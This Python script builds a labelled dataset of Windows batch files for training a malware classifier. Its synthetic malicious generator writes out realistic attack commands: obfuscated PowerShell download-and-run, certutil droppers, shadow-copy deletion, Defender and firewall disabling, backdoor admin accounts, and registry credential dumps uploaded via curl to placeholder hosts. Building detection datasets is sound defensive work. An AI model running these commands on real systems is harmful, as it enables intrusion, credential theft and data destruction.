"""Windows Batch Script (.bat/.cmd) Dataset Builder for VMware Guest experimentation.

Collects real benign Batch scripts from local VM directories (read-only, never executed)
and/or external public repositories, combines them with a clearly labeled, diverse
curated synthetic corpus (including hard-negative benign admin scripts and multi-family
malicious scripts), deduplicates strictly by SHA-256, and writes reproducible
stratified Train / Validation / Test splits.
"""

import argparse
import base64
import csv
import hashlib
import json
import random
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import pandas as pd
from sklearn.model_selection import train_test_split

from app.features.extractor import extract_feature_vector
from app.features.schema import (
    FEATURE_NAMES,
    FEATURE_SCHEMA_VERSION,
    get_feature_schema_metadata,
)


def _sha256_text(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8", errors="ignore")).hexdigest()


def _collect_real_benign_from_vm(max_samples: int = 120) -> list[dict[str, Any]]:
    """Read-only harvest of legitimate .bat/.cmd scripts installed on Windows VM."""
    search_roots = [
        Path(r"C:\Windows\System32"),
        Path(r"C:\Program Files"),
        Path(r"C:\Program Files (x86)"),
    ]
    collected: list[dict[str, Any]] = []
    seen_hashes: set[str] = set()

    for root in search_roots:
        if not root.exists():
            continue
        try:
            for ext in ("*.bat", "*.cmd"):
                for p in root.rglob(ext):
                    if len(collected) >= max_samples:
                        return collected
                    try:
                        size = p.stat().st_size
                        if size < 40 or size > 65536:
                            continue
                        raw = p.read_bytes()
                        if b"\x00" in raw:
                            continue
                        text = raw.decode("utf-8", errors="replace").strip()
                        if len(text) < 30:
                            continue
                        digest = _sha256_text(text)
                        if digest in seen_hashes:
                            continue
                        seen_hashes.add(digest)
                        collected.append(
                            {
                                "filename": p.name,
                                "content": text,
                                "label": 0,
                                "family": "real_windows_utility",
                                "source": str(p.parent),
                                "data_origin": "real_local_system",
                                "sha256": digest,
                            }
                        )
                    except (OSError, PermissionError):
                        continue
        except (OSError, PermissionError):
            continue
    return collected


def _collect_external_samples(external_dir: Path) -> list[dict[str, Any]]:
    """Import externally downloaded real BAT samples from data/raw/external/{benign,malicious}."""
    collected: list[dict[str, Any]] = []
    for sub, label in (("benign", 0), ("malicious", 1)):
        folder = external_dir / sub
        if not folder.exists():
            continue
        for p in folder.rglob("*"):
            if not p.is_file() or p.suffix.lower() not in {".bat", ".cmd", ".txt"}:
                continue
            try:
                raw = p.read_bytes()
                if not raw or len(raw) > 200_000 or b"\x00" in raw:
                    continue
                text = raw.decode("utf-8", errors="replace").strip()
                if len(text) < 20:
                    continue
                collected.append(
                    {
                        "filename": p.name,
                        "content": text,
                        "label": label,
                        "family": f"external_{sub}",
                        "source": str(p.relative_to(external_dir)),
                        "data_origin": "real_external_repo",
                        "sha256": _sha256_text(text),
                    }
                )
            except OSError:
                continue
    return collected


def _generate_synthetic_benign_samples(rng: random.Random, count: int = 180) -> list[dict[str, Any]]:
    """Generate diverse benign Batch scripts including hard-negative admin scripts."""
    samples: list[dict[str, Any]] = []
    dirs = [r"C:\Logs", r"D:\Backups", r"C:\Projects\App", r"C:\Reports", r"C:\Build\Out", r"E:\Archive"]
    services = ["Spooler", "wuauserv", "W32Time", "WinRM", "BITS", "Dhcp", "Dnscache"]
    apps = ["notepad.exe", "calc.exe", "mspaint.exe", "node.exe", "python.exe", "java.exe"]
    hosts = ["127.0.0.1", "localhost", "8.8.8.8", "1.1.1.1", "10.0.0.1", "192.168.1.1"]

    for i in range(count):
        d1 = rng.choice(dirs)
        d2 = rng.choice(dirs)
        svc = rng.choice(services)
        app = rng.choice(apps)
        host = rng.choice(hosts)
        template_id = i % 9

        if template_id == 0:
            # Backup script
            content = (
                f"@echo off\nREM Automated backup job #{i}\n"
                f"set SRC={d1}\nset DST={d2}\\job_{i}\n"
                f"if not exist \"%DST%\" mkdir \"%DST%\"\n"
                f"robocopy \"%SRC%\" \"%DST%\" /MIR /R:2 /W:2 /NP\n"
                f"echo Backup {i} completed at %DATE% %TIME%\n"
            )
            family = "benign_backup"
        elif template_id == 1:
            # Build & test automation script
            content = (
                f"@echo off\nsetlocal\nREM Project build script {i}\n"
                f"set BUILD_DIR={d1}\\build_{i}\n"
                f"if exist \"%BUILD_DIR%\" rmdir /s /q \"%BUILD_DIR%\"\n"
                f"mkdir \"%BUILD_DIR%\"\n"
                f"echo Compiling module_{i}...\n"
                f"copy /y \"{d2}\\config.ini\" \"%BUILD_DIR%\\config.ini\" >nul\n"
                f"endlocal\nexit /b 0\n"
            )
            family = "benign_build"
        elif template_id == 2:
            # Hard-negative: Network diagnostic admin script
            content = (
                f"@echo off\nREM Network health check #{i}\n"
                f"echo Checking connectivity to {host}...\n"
                f"ping -n {rng.randint(2,4)} {host}\n"
                f"ipconfig /all > \"%TEMP%\\netdiag_{i}.txt\"\n"
                f"netstat -ano | findstr LISTENING >> \"%TEMP%\\netdiag_{i}.txt\"\n"
                f"arp -a >> \"%TEMP%\\netdiag_{i}.txt\"\n"
                f"echo Diagnostics saved.\n"
            )
            family = "benign_hard_neg_netdiag"
        elif template_id == 3:
            # Hard-negative: Service health / PowerShell benign query
            content = (
                f"@echo off\nREM Service check utility #{i}\n"
                f"sc query {svc}\n"
                f"powershell -NoProfile -Command \"Get-Service -Name '{svc}' | Format-Table -AutoSize\"\n"
                f"echo Service status check finished ({i}).\n"
            )
            family = "benign_hard_neg_ps_admin"
        elif template_id == 4:
            # Hard-negative: Registry read-only audit + systeminfo
            content = (
                f"@echo off\nREM Inventory audit #{i}\n"
                f"whoami\n"
                f"systeminfo | findstr /B /C:\"OS Name\" /C:\"OS Version\"\n"
                f"reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\" /v ProductName\n"
                f"schtasks /query /fo TABLE | findstr /I \"Update\"\n"
                f"echo Audit #{i} done.\n"
            )
            family = "benign_hard_neg_audit"
        elif template_id == 5:
            # Hard-negative: Restart benign local dev process
            content = (
                f"@echo off\nREM Restart dev worker #{i}\n"
                f"tasklist /FI \"IMAGENAME eq {app}\"\n"
                f"taskkill /IM {app} /T >nul 2>&1\n"
                f"timeout /t {rng.randint(1,3)} /nobreak >nul\n"
                f"echo Cleaned up {app} session {i}.\n"
            )
            family = "benign_hard_neg_process"
        elif template_id == 6:
            # Environment setup script (similar to vcvars / conda activate)
            content = (
                f"@echo off\nREM Developer environment bootstrap #{i}\n"
                f"set APP_HOME={d1}\\tool_{i}\n"
                f"set PATH=%APP_HOME%\\bin;%PATH%\n"
                f"set LOG_LEVEL=INFO\n"
                f"echo Environment configured for %APP_HOME%\n"
            )
            family = "benign_env_setup"
        elif template_id == 7:
            # File cleanup of old logs
            content = (
                f"@echo off\nREM Log rotation script #{i}\n"
                f"forfiles /p \"{d1}\" /s /m *.log /d -{rng.randint(7,30)} /c \"cmd /c del @path\"\n"
                f"echo Rotation #{i} complete.\n"
            )
            family = "benign_log_cleanup"
        else:
            # Benign HTTP health check via curl (no execution!)
            content = (
                f"@echo off\nREM Local API health check #{i}\n"
                f"set TARGET=http://127.0.0.1:{rng.choice([8000,8080,5000,3000])}/health\n"
                f"curl -s -o nul -w \"HTTP %%{{http_code}}\" %TARGET%\n"
                f"echo.\necho Health probe #{i} complete.\n"
            )
            family = "benign_hard_neg_curl"

        samples.append(
            {
                "filename": f"syn_benign_{i:04d}.bat",
                "content": content,
                "label": 0,
                "family": family,
                "source": "batchguard_synthetic_benign_generator_v1",
                "data_origin": "synthetic_curated",
                "sha256": _sha256_text(content),
            }
        )
    return samples


def _caret_obfuscate(word: str, rng: random.Random) -> str:
    out = []
    for idx, ch in enumerate(word):
        out.append(ch)
        if idx < len(word) - 1 and ch.isalpha() and rng.random() < 0.65:
            out.append("^")
    return "".join(out)


def _generate_synthetic_malicious_samples(rng: random.Random, count: int = 240) -> list[dict[str, Any]]:
    """Generate diverse inert malicious Batch script families for static ML training."""
    samples: list[dict[str, Any]] = []
    ips = [f"198.51.100.{rng.randint(10, 240)}" for _ in range(30)] + [
        f"203.0.113.{rng.randint(10, 240)}" for _ in range(30)
    ]
    domains = [
        "cdn-update-check.invalid",
        "telemetry-sync.invalid",
        "win-patch-dl.invalid",
        "static-assets-srv.invalid",
        "sys-stage-node.invalid",
    ]
    payloads = ["upd.exe", "svc_host.exe", "stage.ps1", "runner.bat", "loader.dll", "helper.hta"]
    reg_names = ["WinUpdateSvc", "SysHealthMon", "AudioDriverHost", "OneDriveSyncer", "EdgeHelper"]

    for i in range(count):
        ip = rng.choice(ips)
        dom = rng.choice(domains)
        pl = rng.choice(payloads)
        rname = rng.choice(reg_names) + str(i)
        fam_id = i % 8

        if fam_id == 0:
            # Caret-obfuscated PowerShell download-execute + persistence
            ps_tok = _caret_obfuscate("powershell", rng)
            content = (
                f"@echo off\n"
                f"{ps_tok} -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://{ip}/{i}/{pl}')\"\n"
                f"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {rname} /t REG_SZ /d \"%APPDATA%\\{pl}\" /f\n"
                f"del /f /q \"%~f0\"\n"
            )
            family = "mal_obf_ps_dropper"
        elif fam_id == 1:
            # Encoded PowerShell -enc (UTF-16LE Base64) + Defender exclusion
            ps_inner = (
                f"Add-MpPreference -ExclusionPath $env:TEMP; "
                f"IEX (New-Object Net.WebClient).DownloadString('http://{dom}/s/{i}/{pl}')"
            )
            enc = base64.b64encode(ps_inner.encode("utf-16-le")).decode("ascii")
            content = (
                f"@echo off\n"
                f"powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand {enc}\n"
                f"schtasks /create /tn \"{rname}\" /tr \"%TEMP%\\{pl}\" /sc onlogon /f\n"
            )
            family = "mal_encoded_ps_persistence"
        elif fam_id == 2:
            # Certutil / BITSAdmin dropper + Startup folder + attrib hide
            if i % 2 == 0:
                dl_line = f"certutil -urlcache -split -f http://{ip}/bin/{i}/{pl} \"%TEMP%\\{pl}\""
            else:
                dl_line = f"bitsadmin /transfer job_{i} /download /priority high http://{dom}/f/{i}/{pl} \"%TEMP%\\{pl}\""
            content = (
                f"@echo off\n"
                f"{dl_line}\n"
                f"attrib +h +s \"%TEMP%\\{pl}\"\n"
                f"copy \"%TEMP%\\{pl}\" \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{rname}.bat\"\n"
                f"start /b \"\" \"%TEMP%\\{pl}\"\n"
                f"del /f /q \"%~f0\"\n"
            )
            family = "mal_lolbin_dropper"
        elif fam_id == 3:
            # Ransomware prep: shadow copy & recovery destruction + AV kill + log clear
            content = (
                f"@echo off\nREM stage {i}\n"
                f"vssadmin delete shadows /all /quiet\n"
                f"wmic shadowcopy delete /nointeractive\n"
                f"bcdedit /set {{default}} recoveryenabled no\n"
                f"wbadmin delete catalog -quiet\n"
                f"taskkill /f /im sqlservr.exe\n"
                f"taskkill /f /im MsMpEng.exe\n"
                f"wevtutil cl Application\n"
                f"wevtutil cl Security\n"
            )
            family = "mal_ransomware_prep"
        elif fam_id == 4:
            # DOSfuscation: env substring slicing + fragmented variables + certutil decode
            content = (
                f"@echo off\nsetlocal enabledelayedexpansion\n"
                f"set k1=c\nset k2=e\nset k3=r\nset k4=t\nset k5=u\nset k6=t\nset k7=i\nset k8=l\n"
                f"set t_id={i}\n"
                f"set tmp_cmd=%comspec:~-7,3%%public:~3,2%%systemroot:~0,2%\n"
                f"%k1%%k2%%k3%%k4%%k5%%k6%%k7%%k8% -urlcache -f http://{ip}/d/{i}/b64.txt \"%TEMP%\\b64_{i}.txt\"\n"
                f"certutil -decode \"%TEMP%\\b64_{i}.txt\" \"%TEMP%\\{pl}\"\n"
                f"wmic process call create \"%TEMP%\\{pl}\"\n"
            )
            family = "mal_dosfuscation"
        elif fam_id == 5:
            # Defense evasion + UAC/Policy registry tampering + Firewall off + Backdoor user
            content = (
                f"@echo off\n"
                f"netsh advfirewall set allprofiles state off\n"
                f"powershell -Command \"Set-MpPreference -DisableRealtimeMonitoring $true\"\n"
                f"reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f\n"
                f"net user svc_back_{i} P@ssw0rd!{i} /add\n"
                f"net localgroup administrators svc_back_{i} /add\n"
            )
            family = "mal_evasion_backdoor"
        elif fam_id == 6:
            # Credential dumping (SAM/SYSTEM/SECURITY) + staging & upload
            content = (
                f"@echo off\n"
                f"mkdir \"%PROGRAMDATA%\\cache_{i}\"\n"
                f"reg save hklm\\sam \"%PROGRAMDATA%\\cache_{i}\\s.hiv\" /y\n"
                f"reg save hklm\\system \"%PROGRAMDATA%\\cache_{i}\\y.hiv\" /y\n"
                f"reg save hklm\\security \"%PROGRAMDATA%\\cache_{i}\\c.hiv\" /y\n"
                f"curl -s -X POST -F \"file=@%PROGRAMDATA%\\cache_{i}\\s.hiv\" http://{ip}/upload/{i}\n"
                f"del /f /q \"%~f0\"\n"
            )
            family = "mal_credential_dump"
        else:
            # LOLBin remote execution (mshta / regsvr32 / rundll32) + service persistence
            lolbin = rng.choice(["mshta.exe", "regsvr32.exe /s /n /u /i:", "rundll32.exe"])
            if "regsvr32" in lolbin:
                exec_line = f"{lolbin}http://{dom}/sct/{i}/app.sct scrobj.dll"
            else:
                exec_line = f"{lolbin} http://{ip}/remote/{i}/{pl}"
            content = (
                f"@echo off\n"
                f"po\"\"wershell -w hidden -c \"Add-MpPreference -ExclusionPath '$env:APPDATA'\"\n"
                f"{exec_line}\n"
                f"sc create {rname} binPath= \"cmd.exe /c %APPDATA%\\{pl}\" start= auto\n"
            )
            family = "mal_lolbin_remote_exec"

        samples.append(
            {
                "filename": f"syn_malicious_{i:04d}.bat",
                "content": content,
                "label": 1,
                "family": family,
                "source": "batchguard_synthetic_malicious_generator_v1",
                "data_origin": "synthetic_curated",
                "sha256": _sha256_text(content),
            }
        )
    return samples


def build_dataset(vm_root: Path, seed: int = 42) -> dict[str, Any]:
    """Build deduplicated Batch dataset with stratified Train/Validation/Test splits."""
    if str(vm_root).startswith("\\\\"):
        raise ValueError("Refusing to build dataset on a UNC / Shared Folder path.")

    rng = random.Random(seed)
    data_dir = vm_root / "data"
    raw_benign = data_dir / "raw" / "benign"
    raw_malicious = data_dir / "raw" / "malicious"
    processed_dir = data_dir / "processed"
    for d in (
        raw_benign,
        raw_malicious,
        processed_dir,
        data_dir / "train",
        data_dir / "validation",
        data_dir / "test",
    ):
        d.mkdir(parents=True, exist_ok=True)

    # 1. Gather samples (real local benign + any external repo samples + curated synthetic)
    candidates: list[dict[str, Any]] = []
    real_local = _collect_real_benign_from_vm(max_samples=120)
    external = _collect_external_samples(data_dir / "raw" / "external")
    syn_benign = _generate_synthetic_benign_samples(rng, count=180)
    syn_malicious = _generate_synthetic_malicious_samples(rng, count=260)

    candidates.extend(real_local)
    candidates.extend(external)
    candidates.extend(syn_benign)
    candidates.extend(syn_malicious)

    # 2. Deduplicate strictly by SHA-256 and validate labels
    deduped: list[dict[str, Any]] = []
    seen_sha: set[str] = set()
    duplicates_removed = 0
    for item in candidates:
        sha = item["sha256"]
        if sha in seen_sha:
            duplicates_removed += 1
            continue
        if item["label"] not in (0, 1):
            continue
        seen_sha.add(sha)
        deduped.append(item)

    # 3. Persist raw scripts under data/raw/{benign,malicious}
    records: list[dict[str, Any]] = []
    for idx, item in enumerate(deduped):
        sample_id = f"BAT_{idx:05d}"
        sub_dir = raw_benign if item["label"] == 0 else raw_malicious
        out_name = f"{sample_id}_{Path(item['filename']).stem[:40]}.bat"
        out_path = sub_dir / out_name
        out_path.write_text(item["content"], encoding="utf-8")

        vec = extract_feature_vector(item["content"])
        rec: dict[str, Any] = {
            "sample_id": sample_id,
            "filename": out_name,
            "rel_path": str(out_path.relative_to(data_dir)),
            "label": item["label"],
            "label_name": "Benign" if item["label"] == 0 else "Malicious",
            "family": item["family"],
            "source": item["source"],
            "data_origin": item["data_origin"],
            "sha256": item["sha256"],
            "byte_size": len(item["content"].encode("utf-8")),
        }
        for fname, fval in zip(FEATURE_NAMES, vec):
            rec[fname] = fval
        records.append(rec)

    df = pd.DataFrame(records)

    # 4. Stratified 70 / 15 / 15 split
    train_df, temp_df = train_test_split(
        df, test_size=0.30, random_state=seed, stratify=df["label"]
    )
    val_df, test_df = train_test_split(
        temp_df, test_size=0.50, random_state=seed, stratify=temp_df["label"]
    )

    split_map = {"train": train_df, "validation": val_df, "test": test_df}

    # Verify zero SHA-256 overlap across splits
    assert set(train_df["sha256"]).isdisjoint(set(val_df["sha256"]))
    assert set(train_df["sha256"]).isdisjoint(set(test_df["sha256"]))
    assert set(val_df["sha256"]).isdisjoint(set(test_df["sha256"]))

    df["split"] = "train"
    df.loc[val_df.index, "split"] = "validation"
    df.loc[test_df.index, "split"] = "test"

    df.to_csv(processed_dir / "dataset_features.csv", index=False)
    for split_name, sdf in split_map.items():
        sdf_copy = sdf.copy()
        sdf_copy["split"] = split_name
        sdf_copy.to_csv(data_dir / split_name / "features.csv", index=False)

    origin_counts = df["data_origin"].value_counts().to_dict()
    family_counts = df["family"].value_counts().to_dict()

    manifest = {
        "dataset_name": "BatchGuard Windows Batch Corpus",
        "version": "1.0.0",
        "created_at": datetime.now(timezone.utc).isoformat(),
        "random_seed": seed,
        "feature_schema": get_feature_schema_metadata(),
        "total_samples": int(len(df)),
        "duplicates_removed": int(duplicates_removed),
        "label_distribution": {
            "Benign": int((df["label"] == 0).sum()),
            "Malicious": int((df["label"] == 1).sum()),
        },
        "origin_distribution": {str(k): int(v) for k, v in origin_counts.items()},
        "family_distribution": {str(k): int(v) for k, v in family_counts.items()},
        "splits": {
            "train": {
                "total": int(len(train_df)),
                "Benign": int((train_df["label"] == 0).sum()),
                "Malicious": int((train_df["label"] == 1).sum()),
            },
            "validation": {
                "total": int(len(val_df)),
                "Benign": int((val_df["label"] == 0).sum()),
                "Malicious": int((val_df["label"] == 1).sum()),
            },
            "test": {
                "total": int(len(test_df)),
                "Benign": int((test_df["label"] == 0).sum()),
                "Malicious": int((test_df["label"] == 1).sum()),
            },
        },
        "transparency_note": (
            "Distinguishes real local/external Batch scripts (data_origin=real_*) "
            "from curated synthetic Batch scripts (data_origin=synthetic_curated). "
            "No PowerShell-only datasets are relabeled as Batch datasets."
        ),
    }

    (processed_dir / "dataset_manifest.json").write_text(
        json.dumps(manifest, indent=2), encoding="utf-8"
    )
    print(
        f"[DATASET] Built {manifest['total_samples']} unique BAT samples "
        f"(Benign={manifest['label_distribution']['Benign']}, "
        f"Malicious={manifest['label_distribution']['Malicious']}, "
        f"Real={sum(v for k, v in origin_counts.items() if k.startswith('real_'))}, "
        f"Synthetic={origin_counts.get('synthetic_curated', 0)})."
    )
    return manifest


def main() -> None:
    parser = argparse.ArgumentParser(description="Build BatchGuard AI Windows Batch dataset on VMware.")
    parser.add_argument("--vm-root", type=Path, default=Path(r"C:\BATCHGUARD_AI"))
    parser.add_argument("--seed", type=int, default=42)
    args = parser.parse_args()
    build_dataset(args.vm_root, seed=args.seed)


if __name__ == "__main__":
    main()
